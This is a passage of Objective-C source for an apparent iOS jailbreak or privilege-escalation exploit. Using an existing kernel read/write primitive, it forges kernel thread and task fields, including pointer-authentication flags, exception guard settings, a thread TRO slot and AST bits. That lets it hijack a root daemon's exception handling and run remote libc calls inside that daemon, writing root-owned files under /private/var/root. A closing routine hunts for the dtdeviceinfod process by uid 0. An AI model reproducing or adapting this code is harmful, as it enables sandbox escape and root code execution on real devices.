                             NSString *docProofPath) {
    (void)prefixUnused; (void)selfThread;
    NSMutableArray<NSString *> *steps = [NSMutableArray array];
    out[@"steps"] = steps;
    BOOL sessionOk = NO, restoreVerified = NO;

    // Own-thread bookkeeping (all local variables initialized at declaration; no goto).
    pthread_t helperPthread = NULL, wakePthread = NULL;
    BOOL helperCreated = NO, helperResumed = NO, helperJoined = NO, helperCancelled = NO;
    BOOL wakeCreated = NO, wakeJoined = NO;
    mach_port_t helperMach = MACH_PORT_NULL, dummyMach = MACH_PORT_NULL, wakeMach = MACH_PORT_NULL;
    mach_port_t exPort = MACH_PORT_NULL;
    uint64_t helperThread = 0, dummyThread = 0, dummyTro = 0, wakeThread = 0;
    uint32_t ownerCtid = 0;
    BOOL dummyLocked = NO, dummyMutexSafe = YES, actionsInstalled = NO;
    BOOL machineFlagsPatched = NO, guardPatched = NO, guardFieldsPatched = NO;
    uint32_t origMachineFlags32 = 0, origGuard32 = 0;
    uint64_t origMachInfo = 0, origCode = 0, origSubcode = 0;
    uint64_t origOptionsQ = 0;

    RA4Session s;
    memset(&s, 0, sizeof(s));
    s.targetThread = targetThread; s.targetTask = targetTask; s.targetTro = targetTro;

    do {
        // 1. Snapshot target fields and self-verify thread/tro linkage.
        uint64_t troOwner = 0, troTask = 0;
        uint64_t targetPrev = 0, headLink = 0, firstNext = 0;
        uint32_t targetCtid = 0, targetAst32 = 0;
        uint32_t tgf32 = 0;
        if (!RA4ReadQ(targetThread + RA4_THREAD_OPTIONS, &origOptionsQ)) { RA4Step(steps, @"snap options fail"); break; }
        if (origOptionsQ & RA4_TH_IN_MACH_EXC) { RA4Step(steps, @"target already in mach exception"); break; }
        if (!RA4Read32(targetThread + RA4_THREAD_MACH_FLAGS, &origMachineFlags32)) { RA4Step(steps, @"snap machflags fail"); break; }
        if (!RA4Read32(targetTask + RA4_TASK_EXC_GUARD, &origGuard32)) { RA4Step(steps, @"snap task guard fail"); break; }
        tgf32 = origGuard32;
        if (!RA4ReadQ(targetThread + RA4_GUARD_OSREASON, &origMachInfo) ||
            !RA4ReadQ(targetThread + RA4_GUARD_CODE, &origCode) ||
            !RA4ReadQ(targetThread + RA4_GUARD_SUBCODE, &origSubcode) ||
            !RA4Read32(targetThread + RA4_THREAD_AST, &targetAst32)) { RA4Step(steps, @"snap guard fields fail"); break; }
        if (!RA4ReadPtr(targetThread + RA4_THREAD_T_TRO)) { RA4Step(steps, @"tro reread fail"); break; }
        troOwner = RA4ReadPtr(targetTro + RA4_TRO_OWNER);
        troTask = RA4ReadPtr(targetTro + RA4_TRO_TASK);
        targetCtid = RA4Read32Val(targetThread + RA4_THREAD_CTID);
        targetPrev = RA4ReadPtr(targetThread + RA4_THREAD_CHAIN_PREV);
        headLink = targetTask + RA4_TASK_THREADS;
        firstNext = RA4ReadPtr(headLink);
        if (troOwner != targetThread || troTask != targetTask || targetCtid == 0) {
            RA4Step(steps, [NSString stringWithFormat:@"target tro/ctid mismatch owner=%llx task=%llx ctid=%u", troOwner, troTask, targetCtid]);
            break;
        }
        if (targetPrev != headLink && targetPrev != firstNext) {
            // Allow non-head thread index too: only enforce prev pointer is plausible kernel ptr.
            if (!RA4IsKptr(targetPrev)) { RA4Step(steps, @"target prev not kernel ptr"); break; }
        }

        exPort = RA4CreateExceptionPort();
        if (!MACH_PORT_VALID(exPort)) { RA4Step(steps, @"exPort create fail"); break; }
        out[@"ex_port"] = @(exPort);
        RA4Step(steps, [NSString stringWithFormat:@"%@ pre-snapshot ok origOptions=0x%llx origMf=0x%x guard=0x%x", tag, origOptionsQ, origMachineFlags32, tgf32]);

        // 2. Pre-arm NO_PTRAUTH, task_exc_guard (MP_DELIVER, clear MP_FATAL/MP_CORPSE), guard info fields BEFORE TRO.
        // Pre-enable NO_PTRAUTH so firstException.state is clean raw NO_PTRAUTH snapshot (verified 3x green restore).
        // ADAM rule: keep this bit on target thread lifetime; NEVER restore machine_flags after timeout (no UAF write).
        uint32_t wantMfPre = origMachineFlags32 | 1u;
        uint64_t ownerChk = RA4ReadPtr(targetTro + RA4_TRO_OWNER);
        if (ownerChk != targetThread) { RA4Step(steps, @"tro owner changed before NO_PTRAUTH pre-arm"); break; }
        if (!RA4Write32(targetThread + RA4_THREAD_MACH_FLAGS, wantMfPre) ||
            RA4Read32Val(targetThread + RA4_THREAD_MACH_FLAGS) != wantMfPre) {
            RA4Step(steps, @"pre-arm NO_PTRAUTH write fail"); break;
        }
        machineFlagsPatched = YES; // flag bit left set on lifetime per ADAM; never re-written on cleanup
        s.origOptionsQ = origOptionsQ;

        uint32_t deliverGuard = (tgf32 & ~0xc0u) | 0x10u;
        if (!RA4Write32(targetTask + RA4_TASK_EXC_GUARD, deliverGuard) ||
            RA4Read32Val(targetTask + RA4_TASK_EXC_GUARD) != deliverGuard) { RA4Step(steps, @"task_exc_guard deliver write fail"); break; }
        guardPatched = YES;

        uint64_t machInfo = (7ULL << 32) | 23ULL; // A15 type=7 required -> non-fatal EXC_GUARD path
        uint64_t guardCode = (UINT64_C(1) << 61) | (UINT64_C(256) << 32) | UINT64_C(0xf503);
        BOOL gfWriteOk = RA4WriteQ(targetThread + RA4_GUARD_OSREASON, machInfo) &&
                         RA4WriteQ(targetThread + RA4_GUARD_SUBCODE, 0) &&
                         RA4WriteQ(targetThread + RA4_GUARD_CODE, guardCode);
        uint64_t rbMi = 0, rbCd = 0, rbSub = 0;
        BOOL gfOk = gfWriteOk &&
                    RA4ReadQ(targetThread + RA4_GUARD_OSREASON, &rbMi) &&
                    RA4ReadQ(targetThread + RA4_GUARD_CODE, &rbCd) &&
                    RA4ReadQ(targetThread + RA4_GUARD_SUBCODE, &rbSub) &&
                    rbMi == machInfo && rbCd == guardCode && rbSub == 0;
        guardFieldsPatched = YES;
        if (!gfOk) { RA4Step(steps, @"guard info readback mismatch"); break; }
        RA4Step(steps, @"pre-arm guard fields ok (machInfo type=7)");

        // 3. TRO dance: create dummy, helper, dedicated wake thread.
        uint32_t masks = RA4_INSTALL_MASK;
        if (thread_create(mach_task_self(), &dummyMach) != KERN_SUCCESS ||
            !RA4ResolveThreadFromMachPort(selfTask, dummyMach, &dummyThread, &dummyTro)) {
            RA4Step(steps, @"dummy create/resolve fail"); break;
        }
        out[@"dummy_thread"] = [NSString stringWithFormat:@"0x%llx", dummyThread];
        out[@"target_tro"] = [NSString stringWithFormat:@"0x%llx", targetTro];

        void *setPorts = dlsym(RTLD_DEFAULT, "thread_set_exception_ports");
        if (!setPorts) { RA4Step(steps, @"dlsym setPorts fail"); break; }

        atomic_store(&gRA4HelperExited, 0);
        atomic_store(&gRA4HelperResult, KERN_FAILURE);
        if (pthread_create_suspended_np(&helperPthread, NULL, (void *(*)(void *))setPorts, NULL) != 0 || !helperPthread) {
            RA4Step(steps, @"helper create fail"); break;
        }
        helperCreated = YES;
        helperMach = pthread_mach_thread_np(helperPthread);
        uint64_t helperTro = 0;
        if (!MACH_PORT_VALID(helperMach) ||
            !RA4ResolveThreadFromMachPort(selfTask, helperMach, &helperThread, &helperTro)) {
            RA4Step(steps, @"helper resolve fail"); break;
        }

        arm_thread_state64_t sstate;
        memset(&sstate, 0, sizeof(sstate));
        mach_msg_type_number_t scnt = ARM_THREAD_STATE64_COUNT;
        if (thread_get_state(helperMach, ARM_THREAD_STATE64, (thread_state_t)&sstate, &scnt) != KERN_SUCCESS) {
            RA4Step(steps, @"helper get_state fail"); break;
        }
        arm_thread_state64_set_pc_fptr(sstate, setPorts);
        arm_thread_state64_set_lr_fptr(sstate, (void (*)(void *))RA4HelperExitTrampoline);
        RA4ThreadState st;
        memcpy(&st, &sstate, sizeof(st));
        st.x[0] = dummyMach;
        st.x[1] = masks;
        st.x[2] = exPort;
        st.x[3] = RA4_EXC_BEHAVIOR;
        st.x[4] = ARM_THREAD_STATE64;
        if (!RA4SetHelperThreadState(helperMach, helperThread, &st)) {
            RA4Step(steps, @"helper set_state fail"); break;
        }

        memset(&gRA4WakeCtx, 0, sizeof(gRA4WakeCtx));
        gRA4WakeCtx.dummyMach = dummyMach;
        gRA4WakeCtx.exPort = exPort;
        atomic_store(&gRA4WakeCtx.phase, RA4WakeStarting);
        if (pthread_create(&wakePthread, NULL, RA4WakeMain, &gRA4WakeCtx) != 0 || !wakePthread) {
            RA4Step(steps, @"wake pthread_create fail"); break;
        }
        wakeCreated = YES;
        for (unsigned t = 0; t < 300; ++t) {
            if (atomic_load(&gRA4WakeCtx.phase) == RA4WakeReady) break;
            usleep(10000);
        }
        wakeMach = atomic_load(&gRA4WakeCtx.threadPort);
        if (atomic_load(&gRA4WakeCtx.phase) != RA4WakeReady || !MACH_PORT_VALID(wakeMach) ||
            !RA4ResolveThreadFromMachPort(selfTask, wakeMach, &wakeThread, NULL)) {
            RA4Step(steps, @"wake thread resolve fail"); break;
        }
        ownerCtid = RA4Read32Val(wakeThread + RA4_THREAD_CTID);
        uint64_t m0 = 0;
        if (!ownerCtid || ownerCtid >= RA4_LOCK_NEEDS_WAKEUP ||
            !RA4ReadQ(dummyThread + RA4_THREAD_MUTEX_DATA, &m0) || m0 != 0) {
            RA4Step(steps, [NSString stringWithFormat:@"dummy mutex/ctid precheck fail m0=%llx ctid=%x", m0, ownerCtid]);
            break;
        }

        if (!RA4WriteQ(dummyThread + RA4_THREAD_MUTEX_DATA, (uint64_t)ownerCtid) ||
            RA4Read32Val(dummyThread + RA4_THREAD_MUTEX_DATA) != ownerCtid) {
            RA4Step(steps, @"forge owner write fail"); break;
        }
        dummyLocked = YES;
        dummyMutexSafe = NO;
        RA4Step(steps, @"dummy owner forged ok");

        if (thread_resume(helperMach) != KERN_SUCCESS) { RA4Step(steps, @"helper resume fail"); break; }
        helperResumed = YES;

        uint64_t troSlot = 0, diagSP = 0;
        uint64_t slide = [sHostCtx slide];
        for (int attempt = 0; attempt < 25 && !troSlot; ++attempt) {
            if (attempt) usleep(60000); else usleep(20000);
            troSlot = RA4FindTroSlot(helperThread, dummyTro, masks, slide, &diagSP);
        }
        out[@"helper_saved_sp"] = [NSString stringWithFormat:@"0x%llx", diagSP];
        out[@"tro_slot"] = [NSString stringWithFormat:@"0x%llx", troSlot];
        if (!troSlot) { RA4Step(steps, @"tro slot triple-signature NOT found"); break; }
        RA4Step(steps, [NSString stringWithFormat:@"tro slot found 0x%llx", troSlot]);

        uint64_t slotRb = 0;
        if (!RA4WriteQ(troSlot, targetTro) || !RA4ReadQ(troSlot, &slotRb) || slotRb != targetTro) {
            RA4Step(steps, @"tro slot retarget write/readback fail"); break;
        }
        actionsInstalled = YES;
        RA4Step(steps, @"tro slot patched to targetTro ok");

        // Release & wake (ADAM exact handoff protocol).
        BOOL parkedObserved = NO;
        for (int att = 0; att < 10; ++att) {
            uint64_t lm = 0;
            if (RA4ReadQ(dummyThread + RA4_THREAD_MUTEX_DATA, &lm)) {
                uint32_t low = (uint32_t)lm, hi = (uint32_t)(lm >> 32);
                if ((low & 0x0fffffffU) == ownerCtid && (low & 0xf0000000U) == RA4_LOCK_NEEDS_WAKEUP && hi == 0) {
                    parkedObserved = YES; break;
                }
            }
            usleep(40000);
        }
        if (!parkedObserved) { RA4Step(steps, @"helper not observed parked on dummy mutex"); break; }

        uint64_t handoff = RA4_LOCK_NEEDS_WAKEUP;
        BOOL handoffOk = NO;
        for (int att = 0; att < 4 && !handoffOk; ++att) {
            RA4WriteQ(dummyThread + RA4_THREAD_MUTEX_DATA, handoff);
            uint64_t hv = 0;
            if (RA4ReadQ(dummyThread + RA4_THREAD_MUTEX_DATA, &hv) && hv == handoff) handoffOk = YES;
            else usleep(20000);
        }
        if (!handoffOk) { RA4Step(steps, @"ownerless handoff write/readback fail"); break; }
        dummyMutexSafe = YES;

        if (!RA4IssueWake(&gRA4WakeCtx)) { RA4Step(steps, @"dedicated mutex wake failed"); break; }

        for (unsigned w = 0; w < 600; ++w) {
            if (atomic_load(&gRA4HelperExited)) break;
            usleep(10000);
        }
        int hRes = atomic_load(&gRA4HelperResult);
        if (!atomic_load(&gRA4HelperExited) || hRes != KERN_SUCCESS) {
            RA4Step(steps, [NSString stringWithFormat:@"helper did not succeed exited=%d res=0x%x", atomic_load(&gRA4HelperExited), hRes]);
            break;
        }
        pthread_join(helperPthread, NULL); // SAFE: helperExited == 1
        helperJoined = YES;
        dummyLocked = NO;
        RA4Step(steps, @"TRO helper returned KERN_SUCCESS & joined");

        if (atomic_load(&gRA4WakeCtx.phase) == RA4WakeDone) {
            pthread_join(wakePthread, NULL);
            wakeJoined = YES;
        }

        // 4. Inject guard AST last (+ CPU kick if target currently on a CPU).
        uint32_t curAst = 0;
        RA4Read32(targetThread + RA4_THREAD_AST, &curAst);
        if (!RA4Write32(targetThread + RA4_THREAD_AST, curAst | RA4_AST_GUARD)) {
            RA4Step(steps, @"AST_GUARD write fail"); break;
        }
        uint64_t cpuData = RA4ReadPtr(targetThread + RA4_THREAD_CPU_DATA);
        if (RA4IsKptr(cpuData) && RA4ReadPtr(cpuData + RA4_CPU_ACTIVE_THREAD) == targetThread) {
            uint32_t pend = RA4Read32Val(cpuData + RA4_CPU_PENDING_AST);
            RA4Write32(cpuData + RA4_CPU_PENDING_AST, pend | RA4_AST_GUARD);
        }
        RHFileLog([NSString stringWithFormat:@"[RA4] INJECT ast=0x%x mode=%d thread=0x%llx", RA4_AST_GUARD, mode, targetThread]);

        // 5. Wait initial EXC_GUARD.
        uint32_t firstTimeout = (mode == 0) ? 12000u : (gRA4FirstGuardMsOverride > 0 ? (uint32_t)gRA4FirstGuardMsOverride : 60000u);
        RA4ExceptionMessage firstExc;
        kern_return_t krFirst = RA4WaitException(exPort, &firstExc, firstTimeout);
        if (krFirst != KERN_SUCCESS) {
            RA4Step(steps, [NSString stringWithFormat:@"first EXC_GUARD wait failed kr=0x%x (mode=%d)", krFirst, mode]);
            RA4LogTimeoutDiag(steps, selfTask, exPort, targetThread, targetTro, targetCtid);
            break;
        }
        RA4Step(steps, [NSString stringWithFormat:@"got first exception exc=%u code0=0x%llx code1=0x%llx flags=0x%x pc=0x%llx",
            firstExc.exception, firstExc.codeCount ? firstExc.code[0] : 0,
            firstExc.codeCount >= 2 ? firstExc.code[1] : 0, firstExc.state.flags, firstExc.state.pc]);

        if (firstExc.exception != EXC_GUARD || firstExc.codeCount < 1 || firstExc.code[0] != guardCode) {
            // Unexpected exception on our port: reply its own state (clearing 0x8000) so it can continue, then abort.
            s.pending = firstExc; s.havePending = YES;
            RA4ClearInMachException(&s);
            RA4ReplyException(&firstExc, &firstExc.state);
            s.havePending = NO;
            RA4Step(steps, @"first exception was NOT our guard (replied verbatim)"); break;
        }
        // Store pending & originalState IMMEDIATELY so cleanup can always reply/restore while parked.
        s.originalState = firstExc.state; // keep verbatim (PAC bits & flags) for normal-path kernel round-trip
        s.haveOriginal = YES;
        s.pending = firstExc;
        s.havePending = YES;
        s.exPort = exPort;
        uint64_t rawPcLow = firstExc.state.pc & RA4_USER_VA_MAX;
        uint64_t rawSpLow = firstExc.state.sp & RA4_USER_VA_MAX;
        if (!rawPcLow || !rawSpLow || rawPcLow > RA4_USER_VA_MAX || rawSpLow > RA4_USER_VA_MAX) {
            RA4Step(steps, @"initial guard pc/sp low bits invalid");
            break;
        }
        machineFlagsPatched = YES;
        RA4Step(steps, @"target parked; NO_PTRAUTH pre-enabled ok");

        // 6. Remote calls.
        uint64_t getpidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "getpid");
        uint64_t getuidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "getuid");
        uint64_t geteuidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "geteuid");
        uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
        uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
        if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
        uint64_t openFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "open");
        uint64_t writeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "write");
        uint64_t closeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "close");
        uint64_t chownFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "chown");
        uint64_t chmodFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "chmod");
        if (!getpidFn || !getuidFn || !geteuidFn || !mallocFn || !setjmpFn || !openFn || !writeFn || !closeFn || !chownFn || !chmodFn) {
            RA4Step(steps, @"missing libc dlsym symbols"); break;
        }
        uint64_t rGetpid = RA4TranslateFn(getpidFn, selfSharedSlide, targetSharedSlide);
        uint64_t rGetuid = RA4TranslateFn(getuidFn, selfSharedSlide, targetSharedSlide);
        uint64_t rGeteuid = RA4TranslateFn(geteuidFn, selfSharedSlide, targetSharedSlide);
        uint64_t rMalloc = RA4TranslateFn(mallocFn, selfSharedSlide, targetSharedSlide);
        uint64_t rSetjmp = RA4TranslateFn(setjmpFn, selfSharedSlide, targetSharedSlide);
        uint64_t rOpen = RA4TranslateFn(openFn, selfSharedSlide, targetSharedSlide);
        uint64_t rWrite = RA4TranslateFn(writeFn, selfSharedSlide, targetSharedSlide);
        uint64_t rClose = RA4TranslateFn(closeFn, selfSharedSlide, targetSharedSlide);
        uint64_t rChown = RA4TranslateFn(chownFn, selfSharedSlide, targetSharedSlide);
        uint64_t rChmod = RA4TranslateFn(chmodFn, selfSharedSlide, targetSharedSlide);

        NSString *callErr = nil;
        uint64_t ret = 0;
        if (mode == 0) {
            uint64_t zargs[8] = {0};
            if (!RA4RemoteCall(&s, rGetpid, zargs, 0, NULL, 0, 12000, &ret, &callErr)) {
                RA4Step(steps, [NSString stringWithFormat:@"self-test remote getpid failed: %@", callErr]); break;
            }
            out[@"getpid_ret"] = @(ret);
            out[@"getpid_expected"] = @(getpid());
            RA4Step(steps, [NSString stringWithFormat:@"remote getpid() = %llu (expected %u)", ret, getpid()]);
            sessionOk = ((pid_t)ret == getpid());
        } else {
            uint64_t zargs[8] = {0};
            uint64_t rUid = 0, rEuid = 0, cb = 0;
            if (!RA4RemoteCall(&s, rGetuid, zargs, 0, NULL, 0, 12000, &rUid, &callErr)) { RA4Step(steps, @"getuid fail"); break; }
            if (!RA4RemoteCall(&s, rGeteuid, zargs, 0, NULL, 0, 12000, &rEuid, &callErr)) { RA4Step(steps, @"geteuid fail"); break; }
            out[@"getuid"] = @(rUid);
            out[@"geteuid"] = @(rEuid);
            RA4Step(steps, [NSString stringWithFormat:@"remote getuid=%llu geteuid=%llu", rUid, rEuid]);

            uint64_t margs[8] = {0x1000, 0, 0, 0, 0, 0, 0, 0};
            if (!RA4RemoteCall(&s, rMalloc, margs, 1, NULL, 0, 12000, &cb, &callErr) || !RA4IsUserVA(cb)) {
                RA4Step(steps, [NSString stringWithFormat:@"malloc fail cb=%llx err=%@", cb, callErr]); break;
            }
            out[@"remote_buf"] = [NSString stringWithFormat:@"0x%llx", cb];

            char token[48];
            snprintf(token, sizeof(token), "RA4UID0_%08x%08x", (unsigned)getpid(), (unsigned)mach_absolute_time());
            char content[256];
            snprintf(content, sizeof(content), "UID0_OK token=%s ruid=%llu euid=%llu pid=%u\n",
                     token, rUid, rEuid, targetPid);

            uint8_t stage[0x300];
            memset(stage, 0, sizeof(stage));
            const char *rootPath = "/private/var/root/ra_uid0_proof.txt";
            strncpy((char *)stage + 0x000, rootPath, 0x3f);
            strncpy((char *)stage + 0x040, docProofPath.fileSystemRepresentation ?: "", 0x9f);
            strncpy((char *)stage + 0x0e0, content, 0x7f);

            if (!RA4WriteTargetViaSetjmp(&s, rSetjmp, cb, stage, sizeof(stage), 12000, &callErr)) {
                RA4Step(steps, [NSString stringWithFormat:@"setjmp write strings failed: %@", callErr]); break;
            }
            RA4Step(steps, @"strings written to target via setjmp ok");

            // Write root-owned file in /private/var/root/ (best effort) and in Terminus Documents (primary proof).
            uint64_t aOpen1[8] = {cb + 0x000, 0x601, 0600, 0, 0, 0, 0, 0};
            uint64_t fd1 = (uint64_t)-1;
            RA4RemoteCall(&s, rOpen, aOpen1, 3, NULL, 0, 12000, &fd1, &callErr);
            long long fd1s = (long long)fd1;
            if (fd1s >= 0 && fd1s < 65536) {
                uint64_t aW[8] = {fd1, cb + 0x0e0, strlen(content), 0, 0, 0, 0, 0};
                RA4RemoteCall(&s, rWrite, aW, 3, NULL, 0, 12000, &ret, &callErr);
                uint64_t aC[8] = {fd1, 0, 0, 0, 0, 0, 0, 0};
                RA4RemoteCall(&s, rClose, aC, 1, NULL, 0, 12000, &ret, &callErr);
            }
            out[@"root_var_root_open_fd"] = @(fd1s);

            uint64_t aOpen2[8] = {cb + 0x040, 0x601, 0644, 0, 0, 0, 0, 0};
            uint64_t fd2 = (uint64_t)-1;
            RA4RemoteCall(&s, rOpen, aOpen2, 3, NULL, 0, 12000, &fd2, &callErr);
            long long fd2s = (long long)fd2;
            out[@"docs_proof_open_fd"] = @(fd2s);
            long long wRc = -1, chownRc = -1, chmodRc = -1;
            if (fd2s >= 0 && fd2s < 65536) {
                uint64_t aW2[8] = {fd2, cb + 0x0e0, strlen(content), 0, 0, 0, 0, 0};
                uint64_t rw = -1;
                RA4RemoteCall(&s, rWrite, aW2, 3, NULL, 0, 12000, &rw, &callErr);
                wRc = (long long)rw;
                uint64_t aC2[8] = {fd2, 0, 0, 0, 0, 0, 0, 0};
                RA4RemoteCall(&s, rClose, aC2, 1, NULL, 0, 12000, &ret, &callErr);
            }
            uint64_t aChown[8] = {cb + 0x040, 0, 0, 0, 0, 0, 0, 0};
            RA4RemoteCall(&s, rChown, aChown, 3, NULL, 0, 12000, &ret, &callErr);
            chownRc = (long long)ret;
            uint64_t aChmod[8] = {cb + 0x040, 0644, 0, 0, 0, 0, 0, 0};
            RA4RemoteCall(&s, rChmod, aChmod, 2, NULL, 0, 12000, &ret, &callErr);
            chmodRc = (long long)ret;

            out[@"docs_proof_write_ret"] = @(wRc);
            out[@"docs_proof_chown_rc"] = @(chownRc);
            out[@"docs_proof_chmod_rc"] = @(chmodRc);
            out[@"token"] = @(token);

            // Local independent verification from Terminus (uid 501 sandbox).
            struct stat stbuf;
            memset(&stbuf, 0, sizeof(stbuf));
            int sRc = stat(docProofPath.fileSystemRepresentation, &stbuf);
            out[@"local_stat_rc"] = @(sRc);
            out[@"local_stat_uid"] = @(sRc == 0 ? (int)stbuf.st_uid : -1);
            out[@"local_stat_gid"] = @(sRc == 0 ? (int)stbuf.st_gid : -1);
            out[@"local_stat_mode"] = @(sRc == 0 ? (unsigned long)stbuf.st_mode : 0);
            char readBack[512];
            memset(readBack, 0, sizeof(readBack));
            int lfd = open(docProofPath.fileSystemRepresentation, O_RDONLY);
            ssize_t rn = -1;
            if (lfd >= 0) { rn = read(lfd, readBack, sizeof(readBack) - 1); close(lfd); }
            NSString *rbStr = rn > 0 ? [NSString stringWithUTF8String:readBack] : nil;
            BOOL contentMatch = (rbStr && [rbStr containsString:[NSString stringWithUTF8String:token]]);
            out[@"local_read_bytes"] = @(rn);
            out[@"local_content_match"] = @(contentMatch);

            BOOL statUidZero = (sRc == 0 && stbuf.st_uid == 0);
            BOOL remoteUidZero = (rUid == 0 && rEuid == 0);
            sessionOk = remoteUidZero; // local st_uid==0 verified after restore in l_u4_ra4_run
            RA4Step(steps, [NSString stringWithFormat:@"local verify: stat_rc=%d st_uid=%d contentMatch=%d sessionOk=%d",
                sRc, (int)(sRc == 0 ? stbuf.st_uid : -1), contentMatch, sessionOk]);
        }
    } while (0);

    // --- ordered cleanup: NEVER write targetThread fields unless target is PARKED in our exception ---
    s.exPort = exPort;
    // If we sent a call reply and target has not returned to trap yet, give it a short chance to park.
    if (s.haveOriginal && !s.havePending) {
        RA4ExceptionMessage late1;
        if (RA4WaitException(exPort, &late1, 2000) == KERN_SUCCESS) {
            s.pending = late1; s.havePending = YES;
        }
    }
    // For initial-guard timeout (never parked): give a 1.5s window to harvest a late guard so we can restore cleanly.
    if (!s.havePending) {
        RA4ExceptionMessage late2;
        if (RA4WaitException(exPort, &late2, 1500) == KERN_SUCCESS) {
            s.pending = late2;
            s.havePending = YES;
            if (!s.haveOriginal) { s.originalState = late2.state; s.haveOriginal = YES; }
        }
    }

    BOOL fieldsRestoredWhileParked = NO;
    if (s.havePending && s.haveOriginal) {
        // Target is pinned inside our exception right now -> all thread field restores are UAF-free.
        // IMPORTANT: restore all fields BEFORE final reply releases the thread.
        BOOL preOk = YES;
        if (guardPatched) {
            // Restore task_exc_guard while parked (task struct is process-lifetime).
            if (!RA4Write32(targetTask + RA4_TASK_EXC_GUARD, origGuard32)) preOk = NO;
            guardPatched = NO;
        }
        if (guardFieldsPatched) {
            if (!RA4WriteQ(targetThread + RA4_GUARD_OSREASON, origMachInfo)) preOk = NO;
            if (!RA4WriteQ(targetThread + RA4_GUARD_SUBCODE, origSubcode)) preOk = NO;
            if (!RA4WriteQ(targetThread + RA4_GUARD_CODE, origCode)) preOk = NO;
            guardFieldsPatched = NO;
        }
        // ADAM lifetime rule: machine_flags NO_PTRAUTH bit intentionally NOT restored (also eliminates post-timeout UAF write).
        fieldsRestoredWhileParked = preOk;
        if (RA4ClearInMachException(&s)) {
            if (RA4ReplyException(&s.pending, &s.originalState)) {
                s.havePending = NO;
                RA4ExceptionMessage rep;
                kern_return_t krRep = RA4WaitException(exPort, &rep, 750);
                restoreVerified = (krRep != KERN_SUCCESS);
                if (!restoreVerified) {
                    RA4Step(steps, [NSString stringWithFormat:@"final restore got repeat exception=%u code0=0x%llx code1=0x%llx pc=0x%llx flags=0x%x",
                        rep.exception, rep.codeCount ? rep.code[0] : 0, rep.codeCount >= 2 ? rep.code[1] : 0, rep.state.pc, rep.state.flags]);
                }
            }
        }
    } else {
        // UNPARKED PATH: thread may have exited. Write NOTHING to targetThread and do NOT restore MP_FATAL into task_exc_guard.
        // Leave deliverGuard (MP_FATAL/MP_CORPSE clear) in place so a late guard is non-fatal to our retained live exPort.
        RA4Step(steps, @"unparked cleanup: zero writes to targetThread to prevent UAF zone tamper");
        if (!s.haveOriginal) restoreVerified = YES; // nothing was ever parked/replied by us
    }
    out[@"fields_restored_while_parked"] = @(fieldsRestoredWhileParked);
    out[@"restore_verified"] = @(restoreVerified);
    out[@"guard_received"] = @(s.haveOriginal);
    // Own helper thread: NEVER pthread_join unless gRA4HelperExited==1.
    if (dummyLocked && helperCreated) {
        uint64_t rel = RA4_LOCK_NEEDS_WAKEUP;
        RA4WriteQ(dummyThread + RA4_THREAD_MUTEX_DATA, rel);
        dummyMutexSafe = (RA4Read32Val(dummyThread + RA4_THREAD_MUTEX_DATA) & 0x0fffffffU) == 0;
    }
    if (helperCreated) {
        if (atomic_load(&gRA4HelperExited)) {
            if (!helperJoined) { pthread_join(helperPthread, NULL); helperJoined = YES; }
        } else if (!helperResumed) {
            if (!helperCancelled) { pthread_cancel(helperPthread); helperCancelled = YES; }
        }
        if ((helperJoined || !helperResumed) && MACH_PORT_VALID(helperMach)) {
            mach_port_deallocate(mach_task_self(), helperMach);
        }
    }
    if (wakeCreated) {
        int wph = atomic_load(&gRA4WakeCtx.phase);
        if ((dummyMutexSafe || !dummyLocked) && (wph == RA4WakeStarting || wph == RA4WakeReady)) {
            atomic_store(&gRA4WakeCtx.phase, RA4WakeCancel);
        }
        for (unsigned t = 0; t < 200; ++t) {
            int ph2 = atomic_load(&gRA4WakeCtx.phase);
            if (ph2 == RA4WakeDone || ph2 == RA4WakeCancelled) break;
            usleep(10000);
        }
        int wphEnd = atomic_load(&gRA4WakeCtx.phase);
        if (!wakeJoined && (wphEnd == RA4WakeDone || wphEnd == RA4WakeCancelled)) {
            pthread_join(wakePthread, NULL);
            wakeJoined = YES;
        }
        if (wakeJoined && MACH_PORT_VALID(wakeMach)) mach_port_deallocate(mach_task_self(), wakeMach);
    }

    out[@"helper_joined"] = @(helperJoined);
    out[@"wake_joined"] = @(wakeJoined);
    out[@"helper_exited_flag"] = @(atomic_load(&gRA4HelperExited));
    out[@"dummy_mutex_safe"] = @(dummyMutexSafe);
    out[@"actions_installed"] = @(actionsInstalled);

    BOOL cleanOwn = (helperJoined && wakeJoined);
    BOOL result = sessionOk && restoreVerified && cleanOwn;
    out[@"ok"] = @(result);
    return result;
}

// Find dtdeviceinfod pid and verify p_comm & ucred uid==0. Returns proc/task or NO.
static BOOL RA4FindDtdeviceinfod(uint32_t hintPid, uint32_t *pidOut, uint64_t *procOut, uint64_t *taskOut, uint64_t *taskSlideOut, uint32_t *ucredUidOut) {
    for (unsigned pass = 0; pass < 2; ++pass) {
        uint32_t lo = 1, hi = 6000;
        if (pass == 0) {
            if (hintPid <= 1) continue; // no valid hint: skip hint pass and run full scan
            lo = hintPid; hi = hintPid;
        }
        for (uint32_t pid = lo; pid <= hi && pid != 0; ++pid) {
            uint64_t w[12] = {0};
            BOOL ok = NO;
            [gKrwLock lock];
            ok = [sHostCtx hostFindProcByPID:pid outWords:w error:nil];
            [gKrwLock unlock];
            if (!ok || !w[0]) continue;
            char name[17] = {0};
            if (!RA4ReadRaw(w[0] + RA4_PROC_PCOMM, name, 16)) continue;
            if (strcmp(name, "dtdeviceinfod") != 0) continue;
            uint64_t ucred = w[8] ? RA4Canon(w[8]) : RA4ReadPtr(w[1] + RA4_PROC_RO_UCRED);
            uint64_t task = w[2];
            if (!RA4IsKptr(task) || !RA4IsKptr(ucred)) continue;
            RA4RegRO(ucred); // ucred page SPTM RO — blacklist from writes
            uint32_t uid = RA4Read32Val(ucred + RA4_UCRED_UID);
            if (uid != 0) continue;
            if (pidOut) *pidOut = pid;
